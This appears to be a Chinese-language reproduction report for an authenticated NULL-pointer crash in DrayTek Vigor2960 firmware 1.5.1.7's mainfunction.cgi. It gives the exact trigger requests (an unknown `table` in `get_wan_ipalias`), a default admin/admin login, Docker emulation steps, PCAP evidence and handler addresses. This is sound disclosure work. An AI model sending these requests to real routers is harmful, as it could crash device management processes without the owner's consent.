# VULN-wanipalias-null-deref —— DrayTek Vigor2960 1.5.1.7 认证后 `get_wan_ipalias` 未知 `table` 触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=get_wan_ipalias` 处理（handler vaddr 0x27c04；权限门 0x1e0d4 要求管理员会话）。读 `table`（及 `nomask`），`uci_load("network")`（0x27c74，该配置恒存在），按 `table` 找匹配的 WAN 接口（`static_ip_alias` / `dhcp_ip_alias` / `pppoe_ip_alias`）
- 触发机理：`table` 指向不存在的接口（现有接口名是 `wan1`）时，查找结果为 NULL，handler 不做 NULL 检查就解引用 → SIGSEGV
- 可观察现象（对照 → 触发）：
  - 认证：`action=login`（admin/admin）→ HTTP 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR`
  - 对照：`table=wan1` → HTTP 200，81 字节 JSON `{"response": {"data": [], "status": 0, ...}}`，`signal 11` 行计数 29 → 29（无崩溃）
  - 上下文：`table=w5nosuch` 不带会话 → HTTP 200，83 字节 `{"response": {"status": -10, ...}}`，计数 29 → 29（无崩溃）
  - 触发：`table=w5nosuch` → HTTP **200 且 0 字节 body**；容器 lighttpd 日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `cgi died, pid: ...`（计数 29 → 30）
  - 存活：触发后 `GET /mobile/index.html` 仍 HTTP 200，9776 字节（只杀每请求的 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-wanipalias-null-deref.pcap` —— 86 帧真实 dumpcap 抓包（sha256 `bc20f145e2f58ea21971445d465acdc9c82ecb982b24c03362a67bee3b87ef8a`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-wanipalias-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；同一触发 body 无会话返回 `status -10`，不会到达 handler
- 崩溃判据取两条独立证据：HTTP 侧（200 且 0 字节 body）+ 容器内 vendor lighttpd 日志新增的 `signal 11` 记录
  （`docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out`，统计含 `signal 11` 的行数，**用请求前后的增量**；本次运行起点非 0：29 行）
- 对照 `table=wan1` 走正常路径：返回 `{"data": [], "status": 0, ...}` JSON（当前无别名条目），不崩、不改配置
- 该崩溃是**每请求一个 CGI 子进程**的 SIGSEGV，lighttpd 主进程存活；不构成 web 服务持续不可用
- 依赖容器日志通道（PoC 用本机 `docker exec`；容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）；没有日志通道时判据不成立（PoC 会 FAIL）
- 明确规定不覆盖：真机；崩溃点精确指令（未做 gdb 回溯）；`nomask` 参数的影响；其他 action 的未知 `table` 行为

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；镜像内 `ulimit -c 0`（LAB_CORE=1 才开 core）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon；本次未改任何 UCI 配置
- lighttpd 日志在容器内 `/fw/tmp/log/lighttpd/lighttpd.out`；仿真里崩溃日志前缀是 qemu-user 的 `qemu: uncaught target signal 11`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-wanipalias-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-wanipalias-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-wanipalias-null-deref.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-wanipalias-null-deref.pcap`，86 帧，22 kB，sha256 `bc20f145e2f58ea21971445d465acdc9c82ecb982b24c03362a67bee3b87ef8a`
- 本次运行 nonce：`RV-9adc8ff0385062662540999b`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:07:24Z`，stopped_at=`2026-12-22T04:07:32Z`，tag=`rv-VULN-wanipalias-null-deref-1797912444-2494315`
- 复核：`capinfos evidence/VULN-wanipalias-null-deref.pcap`；`grep -a 'RV-9adc8ff0385062662540999b' evidence/VULN-wanipalias-null-deref.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 POST + 1 个 GET，均有响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` |
| 34 | `action=get_wan_ipalias&table=wan1`（对照） | 42 | 200，81 B JSON `"status": 0` |
| 52 | `action=get_wan_ipalias&table=w5nosuch`，**无**会话（上下文） | 58 | 200，83 B `{"response": {"status": -10, ...}}` |
| 68 | `action=get_wan_ipalias&table=w5nosuch`，带会话（触发） | 72 | 200，0 B |
| 80 | GET `/mobile/index.html`（触发后存活检查） | 82 | 200，9776 B |

### 5.2 关键响应 / 日志

- 对照（`table=wan1`）：HTTP 200，正文 `{"response": {"data": [],"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0}}`，无新增 `signal 11`
- 上下文（`table=w5nosuch` 无 Cookie）：HTTP 200，正文 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`，无新增 `signal 11`
- 触发（`table=w5nosuch`，带会话）：HTTP 200，0 字节 body；`signal 11` 行计数 29 → 30；日志新增：
  - `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  - `(mod_cgi.c.601) cgi died, pid: ...`
- 触发后 `GET /mobile/index.html` → HTTP 200，9776 字节（lighttpd 主进程存活）
- PoC 每次请求都带 `X-Repro-Nonce: RV-9adc8ff0385062662540999b`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前置 | `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` | 日志可读，取 `signal 11` 基线 | 29 行（起点非 0，故用增量） |
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 | `get_wan_ipalias table=wan1` | 200，`"status": 0`，无崩溃 | 200，81 B，`status: 0`；计数 29 → 29 |
| 上下文 | `table=w5nosuch` 无 Cookie | 认证拒绝 `status: -10`，无崩溃 | 200，83 B，`status: -10`；计数 29 → 29 |
| 触发 | `get_wan_ipalias table=w5nosuch` | CGI 崩溃 | 200，0 B；计数 29 → 30，日志有 `qemu: uncaught target signal 11` |
| 存活 | 触发后 `GET /mobile/index.html` | lighttpd 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是「HTTP 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行」，**未做 gdb 回溯**定位具体空指针指令
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 需要管理员会话（PR:H）；未测 operator/user 低权限会话
- 只变动了 `table`；`nomask` 参数虽被 handler 读取，其影响未单独考查；只测了 `w5nosuch` 一个未知名字（hunt 阶段另有 `wan`/`lan`/`w4nosuch` 等同样崩溃的记录）
- 只做了单次触发，未做重复/压测；影响限于每请求 CGI 子进程崩溃（lighttpd 存活）
- `evidence/VULN-wanipalias-null-deref.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真）
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-wanipalias-null-deref.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x27c04；`cgiGetValue("table")` 0x27c18；`uci_load("network")` 0x27c74；权限门 0x1e0d4。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关：同族 `VULN-unknown-config-crash`（`set_table_detail`/`get_subconfig` 的未知 config 名）；其他 NULL 解引用项
- CWE-476: NULL Pointer Dereference
